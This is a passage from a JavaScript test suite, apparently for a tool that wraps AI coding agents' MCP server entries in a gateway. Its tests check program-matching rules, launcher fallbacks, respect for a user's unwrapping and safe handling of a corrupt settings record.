          'npx -y mcp-remote https://a.example',
          ['-y', 'mcp-remote', 'https://b.example'],
          false,
        ],
        ['node', 'node /a/server.js', ['/b/server.js'], false],
        ['node', 'node /a/server.js', ['/a/server.js'], true],
        ['python3', 'python3 -m server', ['-m', 'other'], false],
        ['python3', 'python3 -m server', ['-m', 'server', '--x'], true],
        ['tool', 'tool run a', ['run', 'a', 'b'], false],
        ['npx', 'npx -y @acme/db-mcp --db one', ['-y', '@acme/db-mcp', '--db', 'one'], true],
        ['npx', 'npx -y @acme/db-mcp --db one', ['-y', '@acme/db-mcp', '--db', 'two'], false],
        ['/opt/b/trail', '/opt/a/trail mcp', ['mcp'], false],
      ])('the same program: %s (%s) against %j is %s', (command, upstream, args, same) => {
        wrappedInClaude('api', upstream);
        writeCursor({ api: { command, args } });
        runMcpReconcile();
        expect(cursorServer('api').command).toBe(same ? launcher : command);
      });

      it('two entries that run the same words in different folders are not the same program', () => {
        wrappedInClaude('api', 'node server.js');
        writeCursor({ api: { command: 'node', args: ['server.js'], cwd: '/b' } });
        runMcpReconcile();
        expect(cursorServer('api').command).toBe('node');
      });

      it('without a launcher it uses the Node and script the wrapped entry names in full', () => {
        fs.rmSync(launcher);
        const script = path.join(home, 'node9');
        fs.writeFileSync(script, '');
        writeClaude({
          trail: {
            command: process.execPath,
            args: [script, 'mcp-gateway', '--config-name', 'trail', '--upstream', 'trail mcp'],
          },
        });
        writeCursor({ trail: { command: 'trail', args: ['mcp'] } });
        runMcpReconcile();
        expect(cursorServer('trail').command).toBe(process.execPath);
        expect(cursorServer('trail').args.slice(0, 2)).toEqual([script, 'mcp-gateway']);
      });

      it('mcpAutoWrap does not wrap again what the user unwrapped, and says so', async () => {
        writeConfig({ mode: 'standard', mcpAutoWrap: true });
        const args = ['mcp-gateway', '--config-name', 'solo', '--upstream', 'solo mcp'];
        writeCursor({ solo: { command: 'node9', args } });
        await cli('ungateway', 'solo', '--agent', 'cursor');
        runMcpReconcile();
        expect(cursorServer('solo').command).toBe('solo');
        expect(bodies().join()).toMatch(/ungoverned/);
      });

      it('wraps nothing by itself when the record of settled servers cannot be read', () => {
        fs.writeFileSync(path.join(home, '.node9', 'mcp-wrap-settled.json'), '{broken');
        wrappedInClaude('trail', 'trail mcp');
        writeCursor({ trail: { command: 'trail', args: ['mcp'] } });
        runMcpReconcile();
        expect(cursorServer('trail').command).toBe('trail');
      });
    }
  );
});
